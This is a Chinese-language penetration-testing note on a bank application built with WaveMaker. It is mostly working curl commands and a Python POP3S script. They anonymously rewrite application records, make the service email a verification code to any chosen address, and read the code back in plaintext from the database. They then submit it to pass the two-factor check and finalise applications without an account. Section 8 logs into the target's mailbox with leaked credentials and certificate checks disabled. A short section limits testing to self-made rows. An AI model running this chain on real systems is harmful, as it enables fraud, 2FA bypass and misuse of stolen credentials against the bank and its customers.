# WaveMaker MailSimple.json 邮箱验证码匿名签发 → 匿名写链接管申请单

> 同族三个服务面，职责别混（都在 `/<app>/services/` 下，都是 POST + `Content-Type: application/json`）：
>
> | 端点 | 形态 | 参数契约 | 本事 |
> |---|---|---|---|
> | `hiberDB.json` | SMD 命名 HQL（`select_*` / `update_*` / `delete_*`） | **业务标量 + 末位 `PagingOptions` 对象** | 匿名读写业务实体 |
> | `MailSimple.json` | 普通 Java 服务（Spring bean 导出） | 参数个数 = SMD 声明数，**无 PagingOptions** | 生成并外发验证码 |
> | `runtimeService.json` | 通用 ORM（`read`/`insert`/`delete`） | `<svc>, <Entity FQCN>, null, {properties,filters}, PagingOptions` | 匿名增删改任意实体 |
>
> 三者都无鉴权时 = 无账号完成"建单 → 发码 → 读码 → 提交码 → 置终态"。

## 前置条件

- 能访问 `https://<HOST>/<app>/`（公网 443 TLS 反代同样可用；不需要 Cookie / Authorization / Token / CSRF）。
- 一个 `solicaid` 主键（UUID）。获取途径：
  - 匿名 `runtimeService.json` 的 `insert` 自建一行（前端 `getUUID` 生成，纯 UUIDv4，不是敏感令牌）；
  - 前端地址栏 / 申请人邮件 / 分享链接里已存在的值。
- 一个收件邮箱：自控邮箱，**或**目标自家已泄露凭据的发信邮箱（见 §8，可直接 POP3S 收码）。

## 0) 定位与匿名性判定

```bash
# 方法清单不问部署包：SMD 匿名可下载
curl -sS --noproxy '*' "https://<HOST>/<app>/services/MailSimple.smd"
# 200 + 明文 JSON，含 cajaAhorroMailCodigo / cajaAhorroSmsCodigo 及参数名 = 服务存在且匿名可读

# 判"无鉴权闸"：打一个真实方法看是否返回业务 JSON，而不是 302 → login.html / 401 / 403
curl -sS --noproxy '*' -X POST "https://<HOST>/<app>/services/MailSimple.json" \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"cajaAhorroMailCodigo","params":["<SELF_MAIL>","<solicaid>","probe","probe %codigo%"],"id":1}'
```

`{"result":true}` = 码已生成并外发；`{"result":false}` = 服务通了但业务前置不满足（下一步见 §6）。

## 1) 匿名改绑申请单联系邮箱（写侧负控 + 命中）

先做零副作用负控：`where` 主键用不存在的值，HQL 会真实执行但影响 0 行。

```bash
curl -sS --noproxy '*' -X POST "https://<HOST>/<app>/services/hiberDB.json" \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"update_mail","params":["zznotexist@example.invalid",387,4861248,"zz",true,"Mail","ZZNOTEXIST<非主键>",{"maxResults":0,"firstResult":0}],"id":101}'
# 实测 HTTP 200 {"result":0}  ← NOT 失败：语句下发成功、WHERE 未命中
```

再打自建测试行：

```bash
curl -sS --noproxy '*' -X POST "https://<HOST>/<app>/services/hiberDB.json" \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"update_mail","params":["<SELF_MAIL>",2241,535511,"<任意 captcha 串>",true,"Mail","<solicaid>",{"maxResults":0,"firstResult":0}],"id":11}'
# 实测 HTTP 200 {"result":1}  ← 命中真实行
```

参数序列（以后端 `app-queries.ql.xml` 的 HQL 具名参数顺序为准，**不是**前端 `.a.js` 的调用顺序）：

```
[email, nroarea, nrocelular, captcha, terminos, pantalla, solicaid, PagingOptions]
```

回读核对：`email / nroarea / nrocelular / pantalla / captcha / terminos` 均变为提交值。

## 2) 匿名签发邮箱验证码（本条核心）

```bash
curl -sS --noproxy '*' -X POST "https://<HOST>/<app>/services/MailSimple.json" \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"cajaAhorroMailCodigo","params":["<SELF_MAIL>","<solicaid>","Banco - Código de Verificación.","Tú código de verificación es: %codigo%"],"id":3}'
```

实测：`HTTP 200 {"result":true}`；系统按 `params[0]`（调用方指定的**任意**收件人）经 SMTP 外发，
主题/正文模板也由调用方给（正文里的 `%codigo%` 由服务端替换为真实码）。

服务端实现（反编译 `MailSimple.class` 得出，可与行为互证）：

```
cajaAhorroMailCodigo(para, solicaid, asunto, mensaje):
    生成 4 位数字码 →
    SELECT update_smscod(code, solicaid)      -- 写入申请主表
    SimpleEmail(para, asunto, mensaje.replace("%codigo%", code)).send()
```

即：**码的生成与投递都不校验调用者身份，收件人也不绑申请单上的 email**。

## 3) 把码读回来（明文落库）

验证码以 4 位纯数字明文写进申请主表（本例 `solicitud_ca.smsvalidacion`）。任意只读通道都能取：

```bash
# A. 遗留 JSP SQL 控制台（详见 KB #1001）
curl -sS --noproxy '*' --get "https://<HOST>/<app>/<zzdb*.jsp>" \
  --data-urlencode "db=<db>" \
  --data-urlencode "q=SELECT solicaid,smsvalidacion,smstexto,pantalla,finalizado FROM solicitud_ca WHERE solicaid='<solicaid>'"
# 实测 smsvalidacion=5933（4 位明文）

# B. 或 runtimeService.json read（KB #511）
# C. 或同一 hiberDB.json 的 select_* 方法
```

短信路径同理：`cajaAhorroSmsCodigo` → `update_smstexto` → 落到 `smstexto`（`Api.class`）。

## 4) 过双因子闸（写侧，需授权）

DB 触发器 `solicitud_ca_before_update` 分支逻辑（只读 `pg_proc` 取得）：

```sql
pantalla = 'CODIGOSMS' 时：new.smsconfirmacion <> smsvalidacion 或 new.smstextoconf <> smstexto
                          → raise '>>Código incorrecto.<<'
pantalla = 'SELFIE'    时：要求 selfie 非空
```

因此拿 §3 读出的值回填即可：

```bash
curl -sS --noproxy '*' -X POST "https://<HOST>/<app>/services/hiberDB.json" \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"update_codigosms","params":["<读出的 smsvalidacion>","<smstexto>","CodigoSMS","<solicaid>",{"maxResults":0,"firstResult":0}],"id":12}'
# 期望 {"result":1}（码与库中值一致即不抛 '>>Código incorrecto.<<'）
```

最后 `update_felicitaciones(..., finalizado=true)` 置终态。整条链**不需要任何账号**。

## 5) 判据速查

| 观察 | 结论 |
|---|---|
| `GET services/MailSimple.smd` 200 + 方法列表 | 服务存在、方法名与参数可直接取 |
| `MailSimple.json` → `{"result":true}` | 码已生成、已写库、已 SMTP 外发到指定收件人 |
| `MailSimple.json` → `{"result":false}` | 服务通、业务前置不满足（见 §6），**不是**鉴权拦截 |
| `MailSimple.json` → `{"error":"java.lang.NullPointerException"}` | 参数个数/类型不对 |
| `hiberDB.json` `update_*` → `{"result":1}` | HQL 命中真实行业务字段已被改写 |
| `hiberDB.json` `update_*` → `{"result":0}` | 语句执行成功但 WHERE 未命中（主键类型/值不对，数字主键别加引号） |
| 302 → `login.html` / 401 / 403 | 该 module 单独开了鉴权，换 module 或 `/<app>/pages/...` 路径再试 |

## 6) 失败常见原因

- **`result:false`（首轮踩过）**：目标行 `pantalla='SELFIE'` 且 `selfie` 为空，发码前置不满足。先用 `update_mail` 把 `pantalla` 置 `'Mail'`（实测这一步就让后续发码成功），或 `update_selfie` 补一张图。
- **MailSimple 传了 PagingOptions**：这是普通 Java 服务，多传一个对象会参数不匹配。只有 `hiberDB.json` 的命名 HQL 才吃末位 `{"maxResults":0,"firstResult":0}`；末位传 `null` 会得到 NPE。
- **`Method "... " (N args) not found`**：hiberDB 的 params 长度 ≠ 业务标量数 + 1；或方法名拼错（以 SMD 为准）。
- **打错服务**：命名查询在 `hiberDB.json`；`runtimeService.json` 只认 `read/insert/delete`；`MailSimple` 只管收发码。
- **`solicaid` 不存在**：`update_*` 返回 0、发码可能直接 false。先用 `runtimeService.json` `insert` 自建一行，或从只读 SQL 里取一个已存在的主键。
- **验证码列是空串不是 NULL**：查询用 `<> ''` / `IS NOT NULL` 一起判。
- **走本地代理/fake-ip**：一律 `curl --noproxy '*'`（或 `requests trust_env=False`），否则拿到代理页会造出假 200。

## 7) 纪律

- 只用**自建测试行**（UUID 随机生成、邮箱自控）证明链通；不要对真实客户行执行 `update_*`。
- 测试行的改动无法从日志侧复原时，先把原字段只读备份一次再写。
- 该链的杀伤在于"零账号改申请单"，报告里应把 4 位码与邮箱视为个人数据，不原样外传。

## 8) 用泄露的自有发信邮箱自收码（不依赖任何库读）

目标把自家发信邮箱的 POP3S 口令（明文）暴露在公网，`USER/PASS` 可直接登 995。
由于 §2 的收件人完全由调用方指定，把收件人填成这个箱，就等于让服务端把 OTP 投进一个我们能读的信箱：

```bash
# 1. 发码时收件箱直接填该发信邮箱（无 Cookie）
curl -sS --noproxy '*' -X POST "https://<HOST>/<app>/services/MailSimple.json" \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"cajaAhorroMailCodigo","params":["enviosweb@<DOMAIN>","<solicaid>","ZZOTP<ts>","verificacion %codigo% tag <ts>"],"id":3}'
# → 200 {"result":true}

# 2. 约 12s 后 POP3S 收信（Python poplib，trust 证书或 SSL 上下文）
python3 - <<'PY'
import poplib, ssl
host, port = "<MAIL_HOST>", 995
M = poplib.POP3_SSL(host, port, context=ssl._create_unverified_context())
M.user("<MAILBOX>"); M.pass_("<PASSWORD>")
print(M.stat()[0], "msgs")
print(b"\n".join(M.retr(M.stat()[0])[1]).decode("utf-8", "replace"))  # 取最新一封
M.quit()
PY
```

判据：邮件 `From` 为银行内部发信地址、正文含 4 位码，且与 `smsvalidacion` **完全一致**（实测两侧同为 9217）。
共享信箱里邮件多：靠主题里的唯一 tag 定位（POP3 只能按序号 RETR，先 `STAT` 取总数再从尾部遍历匹配 Subject），
不要盲读；自测完可选 `DELE` 清理，避免污染真实业务信。

## 9) 匿名自建 solicitud 的最小请求（fhinicio 坑）

```bash
curl -sS --noproxy '*' -X POST "https://<HOST>/<app>/services/runtimeService.json" \
  -H 'Content-Type: application/json' \
  --data-binary '{"method":"insert","params":["hiberDB","com.hiberdb.data.SolicitudCa",
   {"solicaid":"<UUID4>","fhinicio":1762882140000,"sessionid":"zzotp<ts>","useragent":"zz",
    "ip":"190.0.0.1","finalizado":false,"tipodispositivo":"WEB","redsocial":"landing"}],"id":3}'
# 200，回显持久化对象（含 solicaid）即建成
```

`fhinicio` 必须是 **epoch 毫秒数字**；传 `"2026-11-11"` 之类字符串会抛 `core.date` 类型转换异常。
其余字段随前端默认值即可，`sessionid` 只是任意串。

## 10) 闭环成立/不成立的判定

- 成立：`MailSimple` 200 `{"result":true}`，且邮件正文码 == 回读的 `smsvalidacion`，且两者都是 4 位数字。
- 不成立：邮件未落箱（收件人写错/信箱满/被拒）、或邮件码与库码不一致、或发码必须带会话。以上任一出现都别急着报闭环。
- POP3S `-ERR authorization failed` = 口令轮换；能连上但一直 `-ERR` = 源 IP 被拒，换出口再试。

## 相关条目

- KB #533 `hiberDB.json` SMD 命名 HQL 匿名执行 `update_*`（PagingOptions 末位形参细节）
- KB #511 `runtimeService.json` 通用 ORM 匿名读写（建测试行 / 回读）
- KB #1001 `solicitud_ca` 验证码明文落库 + 触发器逐值比对（A 路线读侧与触发器的完整证据）